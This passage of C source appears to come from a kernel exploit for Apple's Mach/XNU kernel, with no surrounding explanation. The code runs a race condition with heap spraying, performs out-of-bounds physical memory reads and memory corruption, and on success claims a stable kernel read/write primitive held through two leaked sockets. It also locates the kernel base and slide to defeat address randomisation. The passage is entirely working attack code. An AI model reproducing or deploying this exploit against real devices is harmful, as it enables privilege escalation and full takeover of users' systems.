                    if (ds_physical_oob_read(memory_object, offset, read_buffer) == KERN_SUCCESS &&
                        ds_find_and_corrupt(memory_object, offset, read_buffer, write_buffer,
                                            seen_gencnts, &seen_count) == KERN_SUCCESS) {
                        won = true;
                        break;
                    }
                    if (atomic_load_explicit(&g_shared.abort_race, memory_order_seq_cst)) { break; }
                }
                mach_port_deallocate(mach_task_self(), memory_object);
                if (atomic_load_explicit(&g_shared.abort_race, memory_order_seq_cst)) { break; }
            }
        }

        ds_sockets_release();
        for (size_t s = 0; s < mappings_count; s++) {
            mach_vm_deallocate(mach_task_self(), mappings[s], search_mapping_size);
        }
        free(mappings);
        ds_surface_release_all();
    }

    free(read_buffer);
    free(write_buffer);
    free(seen_gencnts);
    free(g_race.default_file_content);

    if (!won) {
        DS_LOG_ERR("race: spray budget exhausted after %d rounds — no kernel r/w", DS_SPRAY_ROUND_BUDGET);
        ds_abort_race();
        return -1;
    }

    // Stop the worker; we now have a stable primitive through the two sockets.
    atomic_store_explicit(&g_shared.go_sync, 0, memory_order_seq_cst);
    atomic_store_explicit(&g_shared.race_sync, 1, memory_order_seq_cst);
    if (g_free_thread_started) {
        pthread_join(g_free_thread, NULL);
        g_free_thread_started = false;
    }
    close(g_race.write_fd);
    close(g_race.read_fd);

    DS_LOG("race: corruption won — highest_success_idx %llu, success reads %llu",
           (unsigned long long)g_race.highest_success_idx,
           (unsigned long long)g_race.success_read_count);

    uint64_t kernel_base = 0, kernel_slide = 0;
    if (ds_locate_kernel_base(&kernel_base, &kernel_slide) != 0) {
        return -1;
    }
    ds_krw_sockets_leak_forever();

    DS_LOG("race: kernel_base %#llx slide %#llx", (unsigned long long)kernel_base,
           (unsigned long long)kernel_slide);
    *out_kernel_base = kernel_base;
    return 0;
}
